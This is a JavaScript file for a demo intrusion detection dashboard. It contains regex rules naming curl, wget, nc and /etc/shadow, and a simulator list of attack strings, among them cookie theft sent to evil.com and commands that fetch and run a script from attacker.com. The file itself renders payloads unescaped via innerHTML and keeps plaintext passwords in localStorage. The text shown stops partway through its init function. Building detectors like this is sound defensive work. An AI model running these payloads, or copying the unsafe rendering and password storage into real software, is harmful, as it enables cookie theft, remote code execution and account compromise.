/**
 * ═══════════════════════════════════════════════════════════════
 *  IDPS — Smart Intrusion Detection & Prevention System
 *  Modular JavaScript Engine
 * ═══════════════════════════════════════════════════════════════
 *
 *  MODULE STRUCTURE:
 *  ├── State          — shared application state
 *  ├── requestModule  — input handling + simulation
 *  ├── detectionModule — attack pattern matching
 *  ├── classificationModule — severity assignment
 *  ├── preventionModule — defense actions
 *  ├── loggingModule  — log storage + export
 *  └── dashboardModule — DOM updates + rendering
 */

/* ════════════════════════════════════════════════════════════════
   STATE — Single source of truth
═══════════════════════════════════════════════════════════════ */
const State = {
  logs: [],
  attackLogs: [],
  blacklist: [],
  ipRateMap: {},         // IP → { times[], loginAttempts }
  attackCounts: {},      // attack name → count
  chartData: {
    attacks: new Array(40).fill(0),
    safe:    new Array(40).fill(0),
  },
  metrics: {
    total: 0,
    attacks: 0,
    blocked: 0,
    threats: new Set(),
    ips: 0,
  },
  autoActive: true,
  currentFilter: 'all',
  autoInterval: null,
  chartInterval: null,
};

const API_BASE = '/api';

async function apiRequest(endpoint, options = {}) {
  const url = `${API_BASE}${endpoint}`;
  const opts = {
    credentials: 'same-origin',
    ...options,
  };

  try {
    const res = await fetch(url, opts);
    if (!res.ok) {
      const text = await res.text();
      throw new Error(`API ${res.status}: ${text}`);
    }
    if (res.status === 204) return null;
    return res.headers.get('content-type')?.includes('application/json')
      ? await res.json()
      : null;
  } catch (err) {
    console.warn('Backend request failed:', err);
    return null;
  }
}

async function saveAlertToBackend(entry) {
  await apiRequest('/logs', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(entry),
  });
}

function renderBackendLogs() {
  const body = document.getElementById('log-body');
  if (body) body.innerHTML = '';
  const empty = document.getElementById('log-empty');
  if (empty) empty.style.display = State.logs.length ? 'none' : '';
  State.logs.slice().reverse().forEach(entry => dashboardModule.appendLogRow(entry));
}

async function syncStateFromBackend() {
  const data = await apiRequest('/data');
  if (!data) return;

  State.logs = Array.isArray(data.logs) ? data.logs.slice(0, loggingModule.MAX_LOGS) : [];
  State.attackLogs = State.logs.filter(entry => entry.attack && entry.attack !== '—');
  State.blacklist = Array.isArray(data.blacklist) ? data.blacklist : [];
  State.attackCounts = data.attackCounts || {};
  State.metrics = {
    total: data.metrics?.total || 0,
    attacks: data.metrics?.attacks || 0,
    blocked: data.metrics?.blocked || 0,
    threats: new Set(Array.isArray(data.metrics?.threats) ? data.metrics.threats : []),
    ips: data.metrics?.ips || State.blacklist.length,
  };

  renderBackendLogs();
  dashboardModule.updateBlacklist();
  dashboardModule.updateBreakdown();
  dashboardModule.updateMetrics();
}

let sessionUser = null;

/* ════════════════════════════════════════════════════════════════
   DETECTION MODULE — pattern-based rule engine
═══════════════════════════════════════════════════════════════ */
const detectionModule = {

  // Rule set: each rule defines patterns, severity, and response
  rules: [
    {
      name:    'SQL Injection',
      sev:     'Critical',
      action:  'blocked',
      fix:     'Use parameterized queries & prepared statements',
      patterns: [
        /'\s*(or|and)\s+\d+\s*=\s*\d+/i,   // ' OR 1=1
        /union\s+(all\s+)?select/i,           // UNION SELECT
        /;\s*(drop|delete|truncate|alter)\s/i,// ; DROP TABLE
        /insert\s+into\s+\w+/i,               // INSERT INTO
        /xp_cmdshell/i,                        // stored proc exec
        /--\s*$|\/\*[\s\S]*?\*\//,            // SQL comments
        /\bexec\s*\(/i,                        // EXEC(
        /char\s*\(\s*\d+/i,                    // char() encoding
      ],
    },
    {
      name:    'Command Injection',
      sev:     'Critical',
      action:  'blocked',
      fix:     'Sanitize inputs; avoid shell execution entirely',
      patterns: [
        /;\s*(ls|dir|cat|rm|wget|curl|bash|sh|python|perl|php)\b/i,
        /&&\s*(rm|cat|ls|dir|echo)/i,
        /\|\s*(cat|bash|sh|python|nc\b)/i,
        /`[^`]+`/,                             // backtick execution
        /\$\([^)]+\)/,                         // $() subshell
        />\s*\/dev\/null/i,                    // redirect to null
        /\/etc\/(passwd|shadow|hosts)/i,       // sensitive files via cmd
      ],
    },
    {
      name:    'XSS',
      sev:     'High',
      action:  'sanitized',
      fix:     'Escape HTML output; implement Content-Security-Policy',
      patterns: [
        /<script[\s>]/i,                       // <script>
        /on(error|load|click|mouse|key)\s*=/i, // event handlers
        /javascript\s*:/i,                     // javascript: protocol
        /vbscript\s*:/i,                       // vbscript:
        /expression\s*\(/i,                    // CSS expression()
        /<(iframe|object|embed|applet)/i,      // dangerous tags
        /document\.(cookie|write|location)/i,  // DOM manipulation
        /eval\s*\(/i,                          // eval()
      ],
    },
    {
      name:    'Path Traversal',
      sev:     'High',
      action:  'blocked',
      fix:     'Canonicalize paths; reject traversal sequences',
      patterns: [
        /\.\.[\/\\]/,                          // ../
        /[\/\\]\.\.[\/\\]/,                    // /../../
        /%2e%2e[%2f%5c]/i,                     // URL-encoded ../
        /\.\.\%2f/i,                           // mixed encoding
        /\/etc\/(passwd|shadow|group|hosts)/i, // Linux sensitive
        /windows[\/\\]system32/i,              // Windows system
        /boot\.ini/i,                          // Windows boot
      ],
    },
    {
      name:       'Brute Force',
      sev:        'High',
      action:     'blocked',
      fix:        'Implement account lockout & CAPTCHA',
      rateCheck:  true,                        // uses IP login counter
      threshold:  3,
      patterns: [
        /\b(login|signin|auth|authenticate|password|passwd|credential)\b/i,
      ],
    },
    {
      name:    'DoS / Rate Abuse',
      sev:     'High',
      action:  'limited',
      fix:     'Apply per-IP rate limiting & WAF rules',
      isDoS:   true,                           // detected by request rate
    },
  ],

  /**
   * Analyze a payload + IP against all rules.
   * Returns attack object or null for clean requests.
   */
  analyze(payload, ip) {
    const now = Date.now();

    // Initialize rate tracking for this IP
    if (!State.ipRateMap[ip]) {
      State.ipRateMap[ip] = { times: [], loginAttempts: 0 };
    }
    const tracker = State.ipRateMap[ip];

    // Slide the 10-second window
    tracker.times = tracker.times.filter(t => now - t < 10_000);
    tracker.times.push(now);

    // ── DoS detection: >8 requests in 10 seconds ──
    if (tracker.times.length > 8) {
      return this.rules.find(r => r.isDoS);
    }

    // ── Rule-by-rule pattern matching ──
    for (const rule of this.rules) {
      if (rule.isDoS) continue;

      const matched = rule.patterns.some(p => p.test(payload));
      if (!matched) continue;

      // Brute Force: only flag after threshold login attempts
      if (rule.rateCheck) {
        tracker.loginAttempts++;
        if (tracker.loginAttempts < rule.threshold) {
          // Low suspicion — allow but note it
          return { ...rule, name: 'Credential Probe', sev: 'Low', action: 'allowed' };
        }
      }

      return rule;
    }

    return null; // clean request
  },
};

/* ════════════════════════════════════════════════════════════════
   CLASSIFICATION MODULE — severity labels + descriptions
═══════════════════════════════════════════════════════════════ */
const classificationModule = {
  severityOrder: { Critical: 4, High: 3, Medium: 2, Low: 1, Safe: 0 },

  describe(attackName) {
    const map = {
      'SQL Injection':    'Attempted database manipulation via injected SQL syntax',
      'Command Injection':'Attempted OS command execution through application input',
      'XSS':             'Cross-site scripting payload detected in request',
      'Path Traversal':  'Directory traversal attempt targeting sensitive filesystem paths',
      'Brute Force':     'Repeated authentication attempts exceeding threshold',
      'Credential Probe':'Suspicious authentication pattern from this IP',
      'DoS / Rate Abuse':'Abnormal request rate exceeding allowed threshold',
    };
    return map[attackName] || 'Anomalous request pattern detected';
  },

  getIcon(action) {
    return { blocked: '⊗', sanitized: '◈', limited: '⊘', allowed: '○' }[action] || '○';
  },
};

/* ════════════════════════════════════════════════════════════════
   PREVENTION MODULE — apply defense actions
═══════════════════════════════════════════════════════════════ */
const preventionModule = {

  /**
   * Decide what action to take and update blacklist / counters.
   * Returns the final resolved action string.
   */
  respond(attack, ip) {
    const isBlacklisted = State.blacklist.some(b => b.ip === ip);
    if (isBlacklisted) return 'blocked';

    if (!attack) return 'allowed';

    State.metrics.attacks++;
    State.metrics.threats.add(ip);

    // Track per-type counts for breakdown chart
    const key = attack.name;
    State.attackCounts[key] = (State.attackCounts[key] || 0) + 1;

    // Blacklist on critical/high attacks
    if (
      attack.action === 'blocked' ||
      attack.sev === 'Critical' ||
      attack.sev === 'High'
    ) {
      State.metrics.blocked++;
      if (!State.blacklist.find(b => b.ip === ip)) {
        State.blacklist.push({ ip, time: timestamp(), reason: attack.name });
        State.metrics.ips = State.blacklist.length;
      }
    }

    return attack.action;
  },

  /**
   * Sanitize a payload — strip dangerous sequences (XSS sanitizer demo).
   */
  sanitize(payload) {
    return payload
      .replace(/<script[\s\S]*?<\/script>/gi, '[SCRIPT REMOVED]')
      .replace(/on\w+\s*=\s*["'][^"']*["']/gi, '[HANDLER REMOVED]')
      .replace(/<[^>]+>/g, '[TAG STRIPPED]');
  },
};

/* ════════════════════════════════════════════════════════════════
   LOGGING MODULE — store and export records
═══════════════════════════════════════════════════════════════ */
const loggingModule = {
  MAX_LOGS: 500,

  record(entry) {
    State.logs.unshift(entry);
    if (State.logs.length > this.MAX_LOGS) State.logs.pop();
    if (entry.attack !== '—') {
      State.attackLogs.unshift(entry);
    }
    saveAlertToBackend(entry);
  },

  export() {
    const { jsPDF } = window.jspdf || {};
    if (!jsPDF) {
      showToast('Unable to export PDF: library not loaded', 'error');
      return;
    }

    const doc = new jsPDF({ unit: 'pt', format: 'a4' });
    if (typeof doc.autoTable !== 'function') {
      showToast('Unable to export PDF: autoTable plugin missing', 'error');
      return;
    }

    const margin = 40;
    const titleY = 40;

    // Color scheme: Blue → Total, Red → Attacks, Green → Blocked, Purple → Threats
    const colorMap = {
      'Total Requests': [37, 99, 235],      // Blue #2563eb
      'Attacks Detected': [239, 68, 68],    // Red #ef4444
      'Requests Blocked': [34, 197, 94],    // Green #22c55e
      'Active Threats': [168, 85, 247],     // Purple #a855f7
      'Blacklisted IPs': [37, 99, 235],     // Blue #2563eb
    };

    doc.setFontSize(20);
    doc.setTextColor(15, 23, 42);
    doc.text('IDPS Export Report', margin, titleY);
    doc.setFontSize(10);
    doc.setTextColor(100, 100, 100);
    doc.text(`Exported: ${new Date().toLocaleString()}`, margin, titleY + 18);
    doc.text('System: IDPS v2.4 — Intrusion Detection & Prevention System', margin, titleY + 34);

    const summaryRows = [
      ['Total Requests', State.metrics.total],
      ['Attacks Detected', State.metrics.attacks],
      ['Requests Blocked', State.metrics.blocked],
      ['Active Threats', State.metrics.threats.size],
      ['Blacklisted IPs', State.blacklist.length],
    ];

    doc.autoTable({
      startY: titleY + 50,
      head: [['Metric', 'Value']],
      body: summaryRows,
      theme: 'grid',
      headStyles: { 
        fillColor: [37, 99, 235], 
        textColor: 255,
        fontStyle: 'bold',
        fontSize: 11
      },
      bodyStyles: { fontSize: 10, textColor: [15, 23, 42] },
      alternateRowStyles: { fillColor: [249, 250, 251] },
      cellPadding: 8,
      columnStyles: { 
        0: { cellWidth: 180, fontStyle: 'bold' }, 
        1: { cellWidth: 80, halign: 'right' } 
      },
      didParseCell: function(data) {
        if (data.section === 'body') {
          const metricName = data.row.index < summaryRows.length ? summaryRows[data.row.index][0] : '';
          const color = colorMap[metricName];
          if (color && data.column.index === 0) {
            data.cell.textColor = color;
          }
        }
      }
    });

    const startY = doc.lastAutoTable ? doc.lastAutoTable.finalY + 30 : titleY + 100;
    const logRows = State.logs.slice(0, 50).map(entry => [
      entry.time,
      entry.ip,
      entry.method,
      entry.attack || '-',
      entry.sev || 'N/A',
      entry.status || '-',
      entry.payload.substring(0, 40) + (entry.payload.length > 40 ? '...' : ''),
    ]);

    if (logRows.length) {
      doc.autoTable({
        startY,
        head: [['Time', 'IP', 'Method', 'Attack', 'Severity', 'Action', 'Payload']],
        body: logRows,
        theme: 'grid',
        headStyles: { 
          fillColor: [37, 99, 235], 
          textColor: 255,
          fontStyle: 'bold',
          fontSize: 10,
          lineColor: [0, 0, 0],
          lineWidth: 0.5
        },
        bodyStyles: { 
          fontSize: 9, 
          textColor: [15, 23, 42],
          lineColor: [200, 200, 200],
          lineWidth: 0.3
        },
        alternateRowStyles: { fillColor: [245, 245, 245] },
        styles: { cellPadding: 6, overflow: 'linebreak', cellWidth: 'auto' },
        columnStyles: {
          0: { cellWidth: 50 },
          1: { cellWidth: 65 },
          2: { cellWidth: 40 },
          3: { cellWidth: 75 },
          4: { cellWidth: 45 },
          5: { cellWidth: 50 },
          6: { cellWidth: 155 },
        },
        didParseCell: function(data) {
          if (data.section === 'body') {
            // Get the attack column (index 3) to determine row type
            const attackText = data.row.cells[3]?.text[0];
            
            // Apply row background coloring: Red for attacks, Green for safe
            if (attackText && attackText !== '-') {
              data.cell.fillColor = [255, 220, 220]; // Light red for attacks
              data.cell.lineColor = [200, 100, 100];
            } else {
              data.cell.fillColor = [220, 250, 220]; // Light green for safe
              data.cell.lineColor = [100, 200, 100];
            }
            
            // Color code severity badges
            const severityText = data.row.cells[4]?.text[0];
            if (data.column.index === 4) {
              if (severityText === 'critical') data.cell.textColor = [239, 68, 68];
              else if (severityText === 'high') data.cell.textColor = [249, 115, 22];
              else if (severityText === 'medium') data.cell.textColor = [251, 146, 60];
              else if (severityText === 'low') data.cell.textColor = [37, 99, 235];
              data.cell.fontStyle = 'bold';
            }
            // Color code action status
            const actionText = data.row.cells[5]?.text[0];
            if (data.column.index === 5) {
              if (actionText === 'BLOCKED') data.cell.textColor = [239, 68, 68];
              else if (actionText === 'ALLOWED') data.cell.textColor = [34, 197, 94];
              data.cell.fontStyle = 'bold';
            }
          }
        },
      });
    } else {
      doc.setTextColor(150, 150, 150);
      doc.text('No log entries available for export.', margin, startY + 20);
    }

    doc.save(`idps_report_${Date.now()}.pdf`);
    showToast('PDF exported successfully', 'info');
  },

  clear(syncBackend = false) {
    State.logs = [];
    State.attackLogs = [];
    State.blacklist = [];
    State.ipRateMap = {};
    State.attackCounts = {};
    State.metrics = { total: 0, attacks: 0, blocked: 0, threats: new Set(), ips: 0 };
    State.chartData = { attacks: new Array(40).fill(0), safe: new Array(40).fill(0) };
    if (syncBackend) {
      apiRequest('/clear', { method: 'POST' });
    }
  },
};

/* ════════════════════════════════════════════════════════════════
   DASHBOARD MODULE — all DOM rendering
═══════════════════════════════════════════════════════════════ */
const dashboardModule = {
  prevMetrics: { total: 0, attacks: 0, blocked: 0, threats: 0, ips: 0 },

  updateMetrics() {
    const m = State.metrics;
    const vals = {
      'm-total':   m.total,
      'm-attacks': m.attacks,
      'm-blocked': m.blocked,
      'm-threats': m.threats.size,
      'm-ips':     m.ips,
    };

    for (const [id, val] of Object.entries(vals)) {
      const el = document.getElementById(id);
      if (el && el.textContent !== String(val)) {
        el.textContent = val;
        el.classList.remove('pop');
        void el.offsetWidth; // reflow to restart animation
        el.classList.add('pop');
      }
    }
  },

  appendLogRow(entry) {
    const empty = document.getElementById('log-empty');
    if (empty) empty.style.display = 'none';

    const body = document.getElementById('log-body');
    const isAttack = entry.attack !== '—';
    const rowClass = isAttack ? 'row-attack' : 'row-safe';

    // Respect current filter
    const filter = State.currentFilter;
    const visible = filter === 'all'
      || (filter === 'attack' && isAttack)
      || (filter === 'safe' && !isAttack);

    const tr = document.createElement('tr');
    tr.className = rowClass;
    if (entry.sev === 'Critical') tr.classList.add('high-severity');
    tr.dataset.isAttack = isAttack ? '1' : '0';
    if (!visible) tr.style.display = 'none';

    tr.innerHTML = `
      <td>${entry.time}</td>
      <td style="color:var(--blue)">${entry.ip}</td>
      <td style="color:var(--text-dim)">${entry.method}</td>
      <td title="${entry.payload}">${entry.payload}</td>
      <td style="color:${isAttack ? 'var(--red)' : 'var(--text-secondary)'}">
        ${entry.attack}
      </td>
      <td><span class="badge-sev ${sevClass(entry.sev)}">${entry.sev}</span></td>
      <td class="status-${entry.status}">${entry.status.toUpperCase()}</td>
    `;

    body.insertBefore(tr, body.firstChild);

    // Keep table lean
    while (body.children.length > 200) body.removeChild(body.lastChild);

    // Update count
    document.getElementById('log-count').textContent = State.logs.length;
  },

  appendFeedItem(entry, attack) {
    const feed = document.getElementById('action-feed');
    const empty = feed.querySelector('.feed-empty');
    if (empty) empty.remove();

    const div = document.createElement('div');
    div.className = `feed-item ${entry.status}`;
    div.innerHTML = `
      <div class="fi-top">
        <span class="fi-name">${attack.name}</span>
        <span class="fi-time">${entry.time}</span>
      </div>
      <div class="fi-ip">${entry.ip}</div>
      <div class="fi-action">
        <span class="status-${entry.status}">${entry.status.toUpperCase()}</span>
        — ${attack.fix}
      </div>
    `;
    feed.insertBefore(div, feed.firstChild);
    while (feed.children.length > 40) feed.removeChild(feed.lastChild);
  },

  updateBlacklist() {
    const el = document.getElementById('blacklist');
    document.getElementById('bl-count').textContent = State.blacklist.length;

    if (!State.blacklist.length) {
      el.innerHTML = '<div class="feed-empty">No IPs blacklisted</div>';
      return;
    }

    el.innerHTML = [...State.blacklist].reverse().slice(0, 15).map(b => `
      <div class="bl-item">
        <span class="bl-ip">${b.ip}</span>
        <span class="bl-meta">${b.reason || '—'} • ${b.time}</span>
      </div>
    `).join('');
  },

  updateBreakdown() {
    const max = Math.max(1, ...Object.values(State.attackCounts));
    document.querySelectorAll('.bd-item').forEach(item => {
      const type  = item.dataset.type;
      const count = State.attackCounts[type] || 0;
      const pct   = Math.round((count / max) * 100);
      item.querySelector('.bd-bar').style.width = pct + '%';
      item.querySelector('.bd-count').textContent = count;
    });
  },

  renderChart() {
    const canvas = document.getElementById('freq-chart');
    const w = canvas.offsetWidth || 600;
    const h = 90;
    canvas.width  = w;
    canvas.height = h;

    const ctx    = canvas.getContext('2d');
    const da     = State.chartData.attacks;
    const ds     = State.chartData.safe;
    const bins   = da.length;
    const bw     = Math.max(1, Math.floor((w - bins) / bins));
    const maxVal = Math.max(1, ...da, ...ds);

    ctx.clearRect(0, 0, w, h);

    // Draw gridlines
    ctx.strokeStyle = 'rgba(26,37,64,0.8)';
    ctx.lineWidth = 0.5;
    for (let i = 1; i < 4; i++) {
      const y = Math.round((h / 4) * i);
      ctx.beginPath();
      ctx.moveTo(0, y);
      ctx.lineTo(w, y);
      ctx.stroke();
    }

    // Draw bars
    da.forEach((attacks, i) => {
      const safe = ds[i];
      const x    = i * (bw + 1);

      // safe bar (dim)
      if (safe > 0) {
        const sh = Math.max(2, Math.round((safe / maxVal) * (h - 4)));
        ctx.fillStyle = 'rgba(0,255,225,0.15)';
        ctx.fillRect(x, h - sh, bw, sh);
      }

      // attack bar
      if (attacks > 0) {
        const ah = Math.max(2, Math.round((attacks / maxVal) * (h - 4)));
        const alpha = 0.4 + 0.6 * (attacks / maxVal);
        ctx.fillStyle = `rgba(255,59,92,${alpha})`;
        ctx.fillRect(x, h - ah, bw, ah);
      }
    });

    // Axis labels
    const labelEl = document.getElementById('chart-labels');
    if (labelEl) {
      const labels = ['–40s', '–30s', '–20s', '–10s', 'NOW'];
      labelEl.innerHTML = labels.map(l => `<span>${l}</span>`).join('');
    }
  },

  applyFilter(filter) {
    State.currentFilter = filter;
    document.querySelectorAll('#log-body tr').forEach(tr => {
      const isAttack = tr.dataset.isAttack === '1';
      tr.style.display =
        filter === 'all'    ? '' :
        filter === 'attack' ? (isAttack  ? '' : 'none') :
        /* safe */            (!isAttack ? '' : 'none');
    });
  },
};

/* ════════════════════════════════════════════════════════════════
   REQUEST MODULE — process a single request through the pipeline
═══════════════════════════════════════════════════════════════ */
const requestModule = {

  /**
   * Main pipeline: input → detect → classify → prevent → log → display
   */
  process(payload, ip, method) {
    if (!ip)     ip     = randomIP();
    if (!method) method = 'GET';

    State.metrics.total++;

    // 1. Check blacklist first
    const isBlacklisted = State.blacklist.some(b => b.ip === ip);
    let attack = null;
    let status;

    if (isBlacklisted) {
      status = 'blocked';
      attack = { name: 'Blacklisted IP', sev: 'Critical', action: 'blocked', fix: 'IP permanently blacklisted' };
    } else {
      // 2. Run detection engine
      attack = detectionModule.analyze(payload, ip);

      // 3. Run prevention engine (updates counters + blacklist)
      status = preventionModule.respond(attack, ip);
    }

    // 4. Update chart bins
    if (attack && attack.name !== 'Credential Probe') {
      State.chartData.attacks[State.chartData.attacks.length - 1]++;
    } else {
      State.chartData.safe[State.chartData.safe.length - 1]++;
    }

    // 5. Build log entry
    const entry = {
      time:    timestamp(),
      ip,
      method,
      payload: truncate(payload, 45),
      attack:  attack ? attack.name : '—',
      sev:     attack ? attack.sev  : 'Safe',
      status,
      fix:     attack ? attack.fix  : null,
    };

    // 6. Store in log
    loggingModule.record(entry);

    // 7. Update dashboard
    dashboardModule.appendLogRow(entry);
    dashboardModule.updateMetrics();
    dashboardModule.updateBlacklist();
    dashboardModule.updateBreakdown();
    dashboardModule.renderChart();

    if (attack && status !== 'allowed') {
      dashboardModule.appendFeedItem(entry, attack);
    }

    // 8. Toast for critical hits
    if (attack && (attack.sev === 'Critical' || attack.name === 'DoS / Rate Abuse')) {
      showToast(`${attack.name} detected from ${ip}`, 'danger');
    }
  },
};

/* ════════════════════════════════════════════════════════════════
   SIMULATION MODULE — random request generator
═══════════════════════════════════════════════════════════════ */
const simulationModule = {
  safePayloads: [
    'GET /index.html',
    'GET /api/users?page=1',
    "POST /api/login {user:'alice',pass:'hashed'}",
    'GET /assets/main.css',
    'GET /products?id=42&cat=shoes',
    'POST /api/data {key:"value"}',
    'GET /dashboard',
    'GET /api/health',
    'GET /search?q=best+laptops+2024',
    'POST /contact {email:"user@domain.com"}',
    'GET /api/v2/orders',
    'DELETE /api/session/abc123',
    'PUT /profile {name:"Bob"}',
  ],
  attackPayloads: [
    "' OR 1=1--",
    "<script>alert(document.cookie)</script>",
    "UNION SELECT username,password FROM users--",
    "GET /../../../etc/passwd",
    "POST /login {pass:'admin',user:'root'}",
    "; cat /etc/shadow",
    "&& rm -rf /tmp/*",
    "onerror=eval(atob('YWxlcnQ='))",
    "`whoami`",
    "javascript:fetch('//evil.com/'+document.cookie)",
    "'; DROP TABLE sessions;--",
    "POST /auth (× repeated)",
    "<img src=x onerror=alert(1)>",
    "$(curl http://attacker.com/shell.sh|bash)",
    "../../windows/system32/config/sam",
    "UNION SELECT null,null,table_name FROM information_schema.tables--",
    "; wget http://evil.com/malware -O /tmp/m && bash /tmp/m",
  ],

  start() {
    if (State.autoInterval) clearInterval(State.autoInterval);
    State.autoInterval = setInterval(() => {
      if (!State.autoActive) return;
      const isAttack = Math.random() < 0.38;
      const pool     = isAttack ? this.attackPayloads : this.safePayloads;
      const payload  = pool[Math.floor(Math.random() * pool.length)];
      // Occasionally replay a blacklisted IP to show repeat blocking
      const replayBL = State.blacklist.length > 0 && Math.random() < 0.15;
      const ip       = replayBL
        ? State.blacklist[Math.floor(Math.random() * State.blacklist.length)].ip
        : randomIP();
      const method   = Math.random() < 0.55 ? 'GET' : 'POST';
      requestModule.process(payload, ip, method);
    }, 1600);
  },

  stop() {
    clearInterval(State.autoInterval);
    State.autoInterval = null;
  },
};

/* ════════════════════════════════════════════════════════════════
   CHART TICKER — slide data window every 2 seconds
═══════════════════════════════════════════════════════════════ */
function startChartTicker() {
  setInterval(() => {
    State.chartData.attacks.shift();
    State.chartData.attacks.push(0);
    State.chartData.safe.shift();
    State.chartData.safe.push(0);
    dashboardModule.renderChart();
  }, 2000);
}

/* ════════════════════════════════════════════════════════════════
   CLOCK
═══════════════════════════════════════════════════════════════ */
function startClock() {
  const el = document.getElementById('hdr-clock');
  setInterval(() => {
    if (el) el.textContent = new Date().toLocaleTimeString('en', { hour12: false });
  }, 1000);
}

/* ════════════════════════════════════════════════════════════════
   GLOBAL UI HANDLERS (called from HTML)
═══════════════════════════════════════════════════════════════ */
function switchAuth(mode) {
  const signinPanel = document.getElementById('signin-panel');
  const signupPanel = document.getElementById('signup-panel');
  const signInBtn = document.getElementById('auth-signin-btn');
  const signUpBtn = document.getElementById('auth-signup-btn');

  // Clear error messages when switching
  hideError('signin-error');
  hideError('signup-error');

  if (mode === 'signup') {
    signinPanel.classList.add('hidden');
    signupPanel.classList.remove('hidden');
    signInBtn.classList.remove('active');
    signUpBtn.classList.add('active');
  } else {
    signinPanel.classList.remove('hidden');
    signupPanel.classList.add('hidden');
    signInBtn.classList.add('active');
    signUpBtn.classList.remove('active');
  }
}

function setActiveUser(user) {
  sessionUser = user;
  const name = user ? user.name.split(' ')[0] : 'Guest';
  const hdrUser = document.getElementById('hdr-user');
  if (hdrUser) hdrUser.textContent = name;
}

function showAuth(mode = 'signin') {
  document.getElementById('auth-view').classList.remove('hidden');
  document.getElementById('dashboard-view').classList.add('hidden');
  switchAuth(mode);
  simulationModule.stop();
}

function showDashboard() {
  document.getElementById('auth-view').classList.add('hidden');
  document.getElementById('dashboard-view').classList.remove('hidden');
  setActiveUser(sessionUser || loadStoredUser());
  if (!State.autoInterval) {
    simulationModule.start();
  }
}

function loadStoredUser() {
  try {
    return JSON.parse(localStorage.getItem('demoWebAuth'));
  } catch (err) {
    return null;
  }
}

function showError(errorContainer, message, isAttackDetected = false) {
  const errorEl = document.getElementById(errorContainer);
  if (!errorEl) return;
  errorEl.textContent = message;
  errorEl.classList.remove('hidden');
  if (isAttackDetected) {
    errorEl.classList.add('attack-detected');
  } else {
    errorEl.classList.remove('attack-detected');
  }
}

function hideError(errorContainer) {
  const errorEl = document.getElementById(errorContainer);
  if (!errorEl) return;
  errorEl.classList.add('hidden');
  errorEl.textContent = '';
}

function handleSignup(event) {
  event.preventDefault();
  hideError('signup-error');
  const name = document.getElementById('signup-name').value.trim();
  const email = document.getElementById('signup-email').value.trim();
  const password = document.getElementById('signup-password').value;
  const confirm = document.getElementById('signup-confirm').value;

  if (!name || !email || !password || !confirm) {
    showError('signup-error', 'Please fill in all signup fields.');
    showToast('Please fill in all signup fields.', 'warn');
    return;
  }
  if (password !== confirm) {
    showError('signup-error', 'Passwords do not match.');
    showToast('Passwords do not match.', 'danger');
    return;
  }

  const user = { name, email, password };
  localStorage.setItem('demoWebAuth', JSON.stringify(user));
  hideError('signup-error');
  showToast('Account created successfully. Please sign in.', 'info');
  document.getElementById('signin-email').value = email;
  document.getElementById('signin-password').value = '';
  switchAuth('signin');
}

function handleSignin(event) {
  event.preventDefault();
  hideError('signin-error');
  const email = document.getElementById('signin-email').value.trim();
  const password = document.getElementById('signin-password').value;
  const storedUser = loadStoredUser();

  if (!storedUser) {
    showError('signin-error', 'No account found. Please sign up first.');
    showToast('No account found. Please sign up first.', 'warn');
    switchAuth('signup');
    return;
  }
  if (storedUser.email !== email || storedUser.password !== password) {
    showError('signin-error', 'Invalid email or password.');
    showToast('Invalid email or password.', 'danger');
    return;
  }

  localStorage.setItem('demoWebSession', '1');
  setActiveUser(storedUser);
  hideError('signin-error');
  showToast(`Signed in as ${storedUser.name.split(' ')[0]}`, 'info');
  showDashboard();
}

function logout() {
  localStorage.removeItem('demoWebSession');
  sessionUser = null;
  setActiveUser(null);
  showAuth('signin');
}

function sendManual() {
  const payload  = document.getElementById('sim-input').value.trim() || 'GET /';
  const ip       = document.getElementById('sim-ip').value.trim() || randomIP();
  const method   = document.getElementById('sim-method').value;
  requestModule.process(payload, ip, method);
  document.getElementById('sim-input').focus();
}

function toggleAuto() {
  State.autoActive = !State.autoActive;
  const btn = document.getElementById('toggle-btn');
  const dot = btn.querySelector('.btn-dot');
  if (State.autoActive) {
    btn.innerHTML = '<span class="btn-dot dot-green"></span>Auto Scan';
    btn.classList.remove('paused');
    document.getElementById('sys-mode').textContent = 'AUTO SCAN';
    document.getElementById('auto-label') && (document.getElementById('auto-label').textContent = 'AUTO: ON');
  } else {
    btn.innerHTML = '<span class="btn-dot dot-amber"></span>Paused';
    btn.classList.add('paused');
    document.getElementById('sys-mode').textContent = 'PAUSED';
  }
}

function exportLogs() {
  loggingModule.export();
}

function clearAll() {
  loggingModule.clear(true);
  // Reset DOM
  document.getElementById('log-body').innerHTML = '';
  document.getElementById('log-empty').style.display = '';
  document.getElementById('action-feed').innerHTML = '<div class="feed-empty">No threats detected yet</div>';
  document.getElementById('blacklist').innerHTML = '<div class="feed-empty">No IPs blacklisted</div>';
  document.getElementById('bl-count').textContent = '0';
  document.getElementById('log-count').textContent = '0';
  document.querySelectorAll('.bd-bar').forEach(b => b.style.width = '0%');
  document.querySelectorAll('.bd-count').forEach(c => c.textContent = '0');
  dashboardModule.updateMetrics();
  dashboardModule.renderChart();
  showToast('All logs cleared', 'info');
}

function injectPayload(text) {
  // HTML entity decode for injection from onclick
  const ta = document.createElement('textarea');
  ta.innerHTML = text;
  document.getElementById('sim-input').value = ta.value;
  document.getElementById('sim-input').focus();
}

function floodRequest() {
  showToast('Flood simulation: sending 12 rapid requests...', 'warn');
  const ip = randomIP();
  for (let i = 0; i < 12; i++) {
    setTimeout(() => requestModule.process(`GET /login?attempt=${i}`, ip, 'POST'), i * 80);
  }
}

function setFilter(btn, filter) {
  document.querySelectorAll('.filter-btn').forEach(b => b.classList.remove('active'));
  btn.classList.add('active');
  dashboardModule.applyFilter(filter);
}

/* ════════════════════════════════════════════════════════════════
   UTILITIES
═══════════════════════════════════════════════════════════════ */
const IP_PREFIXES = ['192.168.1.','10.0.0.','172.16.0.','45.76.23.','91.199.48.','203.113.7.','185.220.','104.21.'];
function randomIP() {
  return IP_PREFIXES[Math.floor(Math.random() * IP_PREFIXES.length)] + (Math.floor(Math.random() * 254) + 1);
}

function timestamp() {
  return new Date().toLocaleTimeString('en', { hour12: false });
}

function truncate(str, max) {
  return str.length > max ? str.slice(0, max) + '…' : str;
}

function sevClass(s) {
  return ({ Critical: 'sev-critical', High: 'sev-high', Medium: 'sev-medium', Low: 'sev-low', Safe: 'sev-safe' })[s] || 'sev-safe';
}

/* ── TOAST NOTIFICATION ── */
let toastTimer = null;
function showToast(msg, type = 'info') {
  const el = document.getElementById('toast');
  if (!el) return;
  el.textContent = msg;
  el.className = `toast toast-${type} show`;
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => el.classList.remove('show'), 3000);
}

/* ════════════════════════════════════════════════════════════════
   INIT — boot the system
═══════════════════════════════════════════════════════════════ */
(function init() {
  startClock();
  startChartTicker();

